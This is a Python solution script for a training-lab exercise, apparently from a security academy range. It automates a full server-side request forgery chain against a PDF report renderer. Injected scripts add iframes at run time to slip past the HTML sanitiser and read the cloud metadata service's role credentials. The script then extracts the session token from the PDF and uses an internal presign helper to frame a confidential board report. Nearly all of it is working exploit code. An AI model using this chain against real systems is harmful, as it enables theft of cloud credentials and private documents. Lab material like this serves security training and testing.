#!/usr/bin/env python3
"""REST-INS-04 solution: a report's script frames the metadata service, then a presigned board report URL.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

Steps (an Owner's account): find the Reports preview's endpoint, see the sanitiser remove an iframe of an internal
address, render reports whose scripts add the frames at run time (the role list, then the role's credentials), read
the session token out of the PDF, and render a report whose script asks the config service's presign helper (CORS *)
for a URL of nexalink-board-reports/2026/q4/board-report.txt with that token and frames it. Exit 0 once the
dashboard shows the lab solved; 2 when the range refuses a step (the patched build). Standard library only.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zlib

LAB = "rest-ins-04-report-presign"
METADATA = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
PRESIGN = "http://config.nexalink.internal/cloud/presign"
BUCKET, KEY = "nexalink-board-reports", "2026/q4/board-report.txt"
CSRF = re.compile(r'<meta\s+name="csrf-token"\s+content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"')
FRAME_JS = ("var f = document.createElement('iframe'); f.src = SRC; "
            "f.style.cssText = 'width:960px;height:760px;border:0'; document.body.appendChild(f);")


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Site:
    """One origin with its own cookies; no proxy, no automatic redirects."""

    def __init__(self, base: str, headers: dict | None = None):
        self.base = base.rstrip("/")
        self.headers = dict(headers or {})
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, form: dict | None = None, body=None, data: bytes | None = None,
                headers: dict | None = None) -> tuple[int, dict, bytes]:
        hdrs = dict(self.headers, **(headers or {}))
        if form is not None:
            data = urllib.parse.urlencode(form).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        elif body is not None:
            data = json.dumps(body).encode()
            hdrs["Content-Type"] = "application/json"
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=120) as resp:
                return resp.status, dict(resp.headers), resp.read()
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers), exc.read()

    def text(self, method: str, path: str, **kw) -> tuple[int, str]:
        status, _headers, raw = self.request(method, path, **kw)
        return status, raw.decode("utf-8", "replace")

    def json(self, method: str, path: str, **kw) -> tuple[int, dict]:
        status, _headers, raw = self.request(method, path, **kw)
        try:
            data = json.loads(raw)
        except ValueError:
            data = {}
        return status, data if isinstance(data, dict) else {"items": data}

    def csrf(self, path: str) -> str:
        _status, page = self.text("GET", path)
        m = CSRF.search(page)
        if not m:
            raise SystemExit(f"no form token on {path}")
        return html.unescape(m.group(1) or m.group(2))


def sign_in(app: Site, user: str, password: str) -> None:
    status, _h, _b = app.request("POST", "/login", form={"username": user, "password": password,
                                                          "csrf_token": app.csrf("/login")})
    if status not in (302, 303):
        raise SystemExit(f"sign-in as {user} failed (HTTP {status})")


def api_key(app: Site, name: str) -> str:
    """Create an API key on Settings → API keys (at the 10-key limit, revoke the old ones first)."""
    for _attempt in range(2):
        token = app.csrf("/settings/api-keys")
        status, headers, raw = app.request("POST", "/settings/api-keys", form={"name": name, "csrf_token": token})
        page = raw.decode("utf-8", "replace")
        if status in (302, 303):
            _s, page = app.text("GET", urllib.parse.urlsplit(headers.get("Location", "/settings/api-keys")).path)
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):
            app.request("POST", f"/settings/api-keys/{key_id}/revoke", form={"csrf_token": token})
    raise SystemExit("no API key was shown")


def wait_solved(academy: Site, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, state = academy.json("GET", f"/labs/{LAB}/status")
        if status == 200 and state.get("solved"):
            return True
        time.sleep(0.5)
    return False


# -- reading the PDF: objects (object streams included), ToUnicode maps and the text operators ---------------------
def pdf_objects(pdf: bytes) -> dict:
    out = {}
    for m in re.finditer(rb"(\d+)\s+0\s+obj\b(.*?)\bendobj", pdf, re.S):
        body = m.group(2)
        cut = re.search(rb"stream\r?\n", body)
        if not cut:
            out[int(m.group(1))] = (body, None)
            continue
        head, data = body[:cut.start()], re.sub(rb"\r?\n?endstream\s*$", b"", body[cut.end():].rstrip())
        if b"FlateDecode" in head:
            try:
                data = zlib.decompressobj().decompress(data)
            except zlib.error:
                data = b""
        out[int(m.group(1))] = (head, data)
    for head, data in list(out.values()):
        first = re.search(rb"/First\s+(\d+)", head)
        if data is None or b"/ObjStm" not in head or not first:
            continue
        nums = [int(n) for n in data[:int(first.group(1))].split()]
        pairs = list(zip(nums[0::2], nums[1::2]))
        for i, (num, offset) in enumerate(pairs):
            end = pairs[i + 1][1] if i + 1 < len(pairs) else len(data) - int(first.group(1))
            out.setdefault(num, (data[int(first.group(1)) + offset:int(first.group(1)) + end], None))
    return out


def _cmap(data: bytes) -> dict:
    table = {}
    for block in re.findall(rb"beginbfchar(.*?)endbfchar", data, re.S):
        for src, dst in re.findall(rb"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]*)>", block):
            table[int(src, 16)] = bytes.fromhex(dst.decode()).decode("utf-16-be", "replace")
    for block in re.findall(rb"beginbfrange(.*?)endbfrange", data, re.S):
        for lo, hi, rest in re.findall(rb"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>\s*(<[0-9A-Fa-f]*>|\[[^\]]*\])", block):
            lo, hi = int(lo, 16), int(hi, 16)
            if rest.startswith(b"["):
                for i, dst in enumerate(re.findall(rb"<([0-9A-Fa-f]*)>", rest)):
                    table[lo + i] = bytes.fromhex(dst.decode()).decode("utf-16-be", "replace")
                continue
            base = bytes.fromhex(rest[1:-1].decode())
            for i in range(hi - lo + 1):
                table[lo + i] = (int.from_bytes(base, "big") + i).to_bytes(len(base), "big").decode("utf-16-be",
                                                                                                    "replace")
    return table


def _string(token: bytes) -> bytes:
    if token.startswith(b"<"):
        digits = re.sub(rb"\s", b"", token[1:-1])
        return bytes.fromhex((digits + b"0" * (len(digits) % 2)).decode())
    raw, out, i = token[1:-1], bytearray(), 0
    escapes = {b"n": 10, b"r": 13, b"t": 9, b"b": 8, b"f": 12}
    while i < len(raw):
        if raw[i:i + 1] == b"\\" and i + 1 < len(raw):
            octal = re.match(rb"[0-7]{1,3}", raw[i + 1:i + 4])
            if octal:
                out.append(int(octal.group(0), 8) & 0xFF)
                i += 1 + len(octal.group(0))
                continue
            nxt = raw[i + 1:i + 2]
            out += bytes([escapes[nxt]]) if nxt in escapes else nxt
            i += 2
            continue
        out += raw[i:i + 1]
        i += 1
    return bytes(out)


_TOKEN = re.compile(rb"<<|>>|<[0-9A-Fa-f\s]*>|\((?:\\.|[^\\)])*\)|\[|\]|/[^\s/<>\[\]()]+|[-+]?\d*\.?\d+|[A-Za-z'\"*]+",
                    re.S)


def _moved_to(op: bytes, stack: list, y: float) -> float:
    """The text line's vertical position after Td, TD or Tm (rounded, so kerned runs of one line stay together)."""
    nums = [float(s) for s in stack if re.fullmatch(rb"[-+]?\d*\.?\d+", s)]
    if op == b"Tm" and len(nums) >= 6:
        return round(nums[5], 1)
    if op in (b"Td", b"TD") and len(nums) >= 2:
        return round(y + nums[1], 1)
    return y


def pdf_text(pdf: bytes) -> str:
    """The text a PDF draws, one line per text move (fonts with ToUnicode maps, as WeasyPrint and Chromium write)."""
    objs = pdf_objects(pdf)
    fonts = {}
    for num, (head, _data) in objs.items():
        m = re.search(rb"/ToUnicode\s+(\d+)\s+0\s+R", head)
        if m and int(m.group(1)) in objs and objs[int(m.group(1))][1] is not None:
            fonts[num] = (_cmap(objs[int(m.group(1))][1]), 2 if (b"/Identity-H" in head or b"/Type0" in head) else 1)
    names = {}
    for head, _data in objs.values():
        blocks = re.findall(rb"/Font\s*<<(.*?)>>", head, re.S)
        ref = re.search(rb"/Font\s+(\d+)\s+0\s+R", head)
        if ref and int(ref.group(1)) in objs:
            blocks.append(objs[int(ref.group(1))][0])
        for block in blocks:
            for name, num in re.findall(rb"/([^\s/<>\[\]()]+)\s+(\d+)\s+0\s+R", block):
                if int(num) in fonts:
                    names[name] = fonts[int(num)]
    lines = []
    for _head, data in objs.values():
        if not data or b"BT" not in data or b"Tf" not in data:
            continue
        font, line, stack, y, last_y = ({}, 1), [], [], 0.0, 0.0
        for tok in _TOKEN.findall(data):
            if tok == b"Tf" and len(stack) >= 2 and stack[-2].startswith(b"/"):
                font = names.get(stack[-2][1:], ({}, 1))
            elif tok in (b"Tj", b"'", b'"', b"TJ"):
                table, width = font
                for s in stack:
                    if s.startswith((b"<", b"(")) and not s.startswith(b"<<"):
                        raw = _string(s)
                        for i in range(0, len(raw) - width + 1, width):
                            code = int.from_bytes(raw[i:i + width], "big")
                            line.append(table.get(code, chr(code) if width == 1 else ""))
                    elif re.fullmatch(rb"[-+]?\d*\.?\d+", s) and float(s) < -200:
                        line.append(" ")
            elif tok in (b"Td", b"TD", b"Tm", b"T*"):
                y = _moved_to(tok, stack, y)
                if line and (tok == b"T*" or y != last_y):     # a new line, not a kerned run of the same one
                    lines.append("".join(line))
                    line = []
                last_y = y
            stack = [] if re.fullmatch(rb"[A-Za-z'\"*]+", tok) else stack + [tok]
        if line:
            lines.append("".join(line))
    return "\n".join(lines)


def render(api: Site, title: str, body: str) -> tuple[int, dict, str]:
    """POST /api/v2/reports/render; (status, answer, text of the PDF)."""
    status, out = api.json("POST", "/api/v2/reports/render", body={
        "title": title, "html": f"<!doctype html><html><body style='font-family:sans-serif'><h1>{title}</h1>"
                                f"{body}</body></html>"})
    if status != 200 or not out.get("download_url"):
        return status, out, ""
    _s, _h, pdf = api.request("GET", out["download_url"])
    return status, out, pdf_text(pdf)


def frame_script(src_js: str) -> str:
    return "<script>" + FRAME_JS.replace("SRC", src_js) + "</script>"


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    app, academy = Site(args.app), Site(args.academy)
    sign_in(app, args.user, args.password)
    api = Site(args.app, {"Authorization": f"Bearer {api_key(app, 'report previews')}", "Accept": "application/json"})
    _s, page = app.text("GET", "/reports")
    endpoint = re.search(r'data-endpoint="([^"]+)"', page)
    print("1. Signed in as", args.user, "(Owner); the Reports preview posts to",
          endpoint.group(1) if endpoint else "(not found)")

    status, _out, text = render(api, "Q4 overview", f"<iframe src='{METADATA}'></iframe>")
    print(f"2. A static iframe of {METADATA} -> HTTP {status}; the PDF shows only:", " / ".join(text.split("\n")[:3]))

    status, out, text = render(api, "Q4 overview", frame_script(json.dumps(METADATA)))
    print(f"3. A script that adds the same iframe at run time -> HTTP {status}", out.get("error") or "")
    if status != 200:
        print("   refused: the patched build sends every request the page makes through the policy")
        return 2
    roles = [line.strip() for line in text.splitlines() if line.strip() and line.strip() != "Q4 overview"]
    if not roles:
        return 2
    role = roles[0]
    print("   the PDF shows the instance's role:", role)

    status, out, text = render(api, "Q4 overview", frame_script(json.dumps(METADATA + role)))
    flat = re.sub(r"\s+", "", text)
    token = re.search(r'"Token":"([A-Za-z0-9+/=]+)"', flat)
    akid = re.search(r'"AccessKeyId":"([A-Z0-9]+)"', flat)
    print(f"4. A frame of the role's credentials -> HTTP {status}; access key {akid.group(1) if akid else '-'}, "
          f"session token of {len(token.group(1)) if token else 0} characters")
    if not token:
        return 2

    request = json.dumps({"token": token.group(1), "bucket": BUCKET, "key": KEY})
    script = ("<script>fetch(" + json.dumps(PRESIGN) + ", {method: 'POST', headers: {'Content-Type': "
              "'application/json'}, body: " + json.dumps(request) + "}).then(function (r) { return r.json(); })"
              ".then(function (d) { var p = document.createElement('p'); p.textContent = d.url || d.error; "
              "document.body.appendChild(p); if (d.url) { " + FRAME_JS.replace("SRC", "d.url") + " } });</script>")
    status, out, text = render(api, "Board pack", script)
    reference = re.search(r"Report reference:\s*([A-Za-z0-9]+)", text)
    print(f"5. A script that asks {PRESIGN} for {BUCKET}/{KEY} with the token and frames the URL -> HTTP {status}")
    print("   the PDF shows the board report; report reference:", reference.group(1) if reference else "(not found)")
    if not reference:
        return 2
    solved = wait_solved(academy)
    print("6. The dashboard shows the lab", "solved" if solved else "not solved yet")
    return 0 if solved else 1


if __name__ == "__main__":
    sys.exit(main())
